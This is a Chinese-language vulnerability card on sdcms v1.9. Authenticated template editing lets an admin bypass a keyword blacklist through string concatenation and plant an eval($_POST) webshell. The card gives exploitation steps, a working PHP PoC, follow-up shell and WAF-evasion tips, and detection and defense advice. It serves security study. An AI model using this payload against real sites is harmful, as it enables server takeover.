---
id: web-php-rce-sdcms-theme-edit-checkbad-concat-webshell
title: sdcms v1.9 后台模板编辑写文件：check_bad 关键字黑名单用字符串拼接绕过，经模板 include 在站点根生成一句话
type: scenario
domain: web
path: web/php/rce
technique: sdcms-theme-edit-checkbad-concat-bypass-webshell
tags:
- php
- sdcms
- cms
- backend
- arbitrary-file-write
- blacklist-bypass
- string-concat
- webshell
- template
cve:
- CVE-2019-9651
- CVE-2018-19520
severity: high
confidence: high
affected_versions: sdcms 1.9（原文标注；同一漏洞在 v1.6/v1.7 分别对应 CVE-2018-19520/CVE-2019-9651）
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1231
  verified_at: '2026-12-14T07:55:47+08:00'
  notes: 已对照原文及图01-02核对：themecontroller edit的decode与str_replace、check_bad正则、file_put_contents写theme、拆分拼接payload、default/top.php保存、chonger.php POST 1=phpinfo执行PHP5.6.9均一致；CVE归属按原文核对为CVE-2019-9651对应v1.7、CVE-2018-19520对应v1.6，卡内表述正确；affected_versions sdcms 1.9依原文标题与实测版本
url: /docs/web/php/rce/web-php-rce-sdcms-theme-edit-checkbad-concat-webshell/
draft: false
kb_aliases:
- sdcms 后台 getshell
- themecontroller.php edit
- check_bad 绕过
- 字符串拼接绕过关键字过滤
- CVE-2019-9651
- CVE-2018-19520
---

## 一句话结论

sdcms v1.9 后台「系统管理→模板管理→编辑模板」的 `themecontroller.php` 的 `edit()` 把编辑内容经 `check_bad` 关键字黑名单过滤后 `file_put_contents` 写入 `theme/<文件名>`；黑名单只匹配字面关键字，用字符串拼接（`'file_p'.'ut_contents'`、`'ev'.'al'`、`'$_PO'.'ST'`）即可绕过，把写马代码保存进首页会 `require` 的 `top.php`，访问首页即在站点根生成 `chonger.php` 一句话。

## 原理

- **写文件点**：`app/admin/controller/themecontroller.php` 的 `edit()` 中，`$dir=$this->decode(F('t0')); $dir=str_replace('..','',$dir); $root='theme/'.$dir;`，内容 `$text=self::deal_text($_POST['t2'])` 经 `check_bad($text)` 校验后 `if(!APP_DEMO) file_put_contents($root,$text);`；若 `$root` 含 `.php` 还会在内容前拼接 `<?php if(!defined('IN_SDCMS')) exit;?>`。文件名由后台模板管理界面提供（如 `default/top.php`），编辑保存即写回该模板文件。
- **黑名单实现**：`app/function.php` 的 `check_bad()` 用 `preg_match_all("/(phpinfo|eval|file_put_contents|file_get_contents|passthru|exec|chroot|scandir|proc_open|delfolder|unlink|mkdir|fopen|fread|fwrite|fputs|tmpfile|flock|chmod|delete|assert|_post|_get|_request|_file|create_function|array_walk|preg_replace|cookie)/Ui",$str,$match)` 统计命中次数。正则只匹配**连续字面量**，不理解 PHP 的字符串拼接与运行时求值。
- **为什么绕过成立**：把关键字拆成两段再用 `.` 拼接，提交的文本中不出现任何被拦的完整关键字：
  - `$a = 'file_p'.'ut_contents';` 运行时得到 `file_put_contents`；
  - `$data = '<?php ev'.'al($_PO'.'ST[1])?>';` 运行时得到 `<?php eval($_POST[1])?>`；
  - `$a("chonger.php",$data);` 以变量函数方式调用写文件。
- **为什么能执行**：sdcms 首页会 `require` 主题的 `top.php` 等模板文件；保存后的 `top.php` 开头虽有 `if(!defined('IN_SDCMS')) exit;` 保护，但被应用正常包含时 `IN_SDCMS` 已定义，保护不生效，后续注入的 PHP 代码执行，`file_put_contents` 以站点根为工作目录写出 `chonger.php`，形成独立的一句话木马。
- **CVE 背景**：原文指出同族漏洞在 v1.7 对应 CVE-2019-9651、v1.6 对应 CVE-2018-19520，官方修复方式只是不断往黑名单里加关键字，并未改变"后台可写 PHP 模板 + 黑名单过滤"的结构，因此字符串拼接等变形仍可绕过（原文对 v1.9 实测成功）。

## 触发条件

- 目标为 sdcms v1.9（原文标题/环境标注），后台管理员会话可用（`?m=admin&c=theme`）。
- 站点 `APP_DEMO` 为 false（非演示模式），`theme/` 目录对 Web 进程可写。
- 被编辑的模板文件会被前台页面 `require`（如 `top.php`），且站点根目录可写（写 `chonger.php`）。
- `check_bad` 未升级为语义化/白名单校验（只拦字面关键字）。

## 利用步骤

1. 登录后台，访问 `/?m=admin&c=theme&a=index` 进入模板管理，选择 `default` 主题下任一 PHP 模板（原文选 `top.php`）。
2. 在「内容」框提交拆分拼接的写马代码（见 PoC），文件名保持 `default/top.php`，保存。
3. 访问站点首页，触发首页 `require` 被修改的模板，执行注入代码，在站点根生成 `chonger.php`。
4. 访问 `/chonger.php`，POST `1=phpinfo();` 验证执行；随后可写入更完整的大马/内存马。
5. 若目标对 `file_put_contents` 等词另有 WAF 层，可继续换 `chr()` 拼接、`base64_decode` 等未列入黑名单的构造方式。

## PoC

模板编辑内容（原文 payload）：

```php
<?php
$a = 'file_p'.'ut_contents';
$data = '<?php ev'.'al($_PO'.'ST[1])?>';
$a("chonger.php",$data);
?>
```

保存后访问首页，再访问 `/chonger.php`，POST `1=phpinfo();` 即可执行。

## 变体与关联

- 黑名单绕过通用手法：`chr()` 拼接函数名 + 变量函数调用见 [[web-php-rce-chr-concat-variable-function-blacklist-bypass]]；其它等价改写见 [[web-php-rce-command-name-blacklist-equivalent-rewrites]]。
- 同类"后台模板编辑写 PHP"产品卡：BlueCMS tpl_name 穿越（[[web-php-rce-bluecms-tpl-manage-tpl-name-traversal-write]]）、cmseasy 模板保存（[[web-php-rce-cmseasy-cve-2021-42643-template-save-file-write]]）等，差异在入口与过滤实现。
- 若模板文件不被前台引用，可直接编辑首页模板或寻找被 include 的公共模板；若主题目录不可写，换 `_note.php` 等写点观察。

## 检测与防御

- 检测：后台 `c=theme&a=edit` 请求内容含字符串拼接、变量函数调用、`chonger.php` 等新文件名；`theme/` 目录与站点根出现新增/变更 PHP 文件；前台首页访问后短时间内出现未知 PHP 文件。
- 防御：生产环境关闭后台模板编辑或仅允许非 PHP 模板；对写入内容做白名单/语法校验而非关键字黑名单；模板目录与站点根禁止 Web 进程写入可执行文件；后台最小权限与操作审计；升级到修复版本。
